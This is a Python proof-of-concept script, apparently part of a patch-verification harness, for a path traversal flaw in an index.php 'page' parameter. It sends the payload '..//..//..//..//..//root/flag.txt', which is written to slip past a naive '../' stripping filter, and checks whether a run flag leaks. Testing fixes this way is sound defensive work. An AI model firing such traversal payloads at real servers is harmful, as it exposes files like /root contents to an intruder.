"""Variant (class: path traversal / local file include, CWE-22).

Same sink and entry point as the PoC, but the climb is written with ``..//`` (doubled slashes).
The path still resolves out of the web root to the flag on the unfiltered upstream, so it is a
second working upstream technique; a naive ``str_replace('../', '')`` blocklist mangles it, so
like the PoC it is blocked by that bad fix and only a root-cause allowlist stops it.

Contract: as ``poc_target.py`` (argv[1] = edge URL; ARES_RUN_FLAG = fresh flag; verdict is the
last stdout line + exit code; the flag is never printed).
"""
import os
import sys
import urllib.error
import urllib.parse
import urllib.request

flag = os.environ["ARES_RUN_FLAG"]
base = sys.argv[1].rstrip("/")

# "..//" collapses to "../" in the filesystem, reaching /root/flag.txt from the web root.
PAYLOAD = "..//..//..//..//..//root/flag.txt"

url = base + "/index.php?page=" + urllib.parse.quote(PAYLOAD, safe="")
try:
    body = urllib.request.urlopen(url, timeout=25).read().decode("utf-8", "replace")  # noqa: S310
except urllib.error.HTTPError as exc:
    body = exc.read().decode("utf-8", "replace")
except Exception:  # noqa: BLE001
    print("inconclusive")
    sys.exit(2)

if flag in body:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
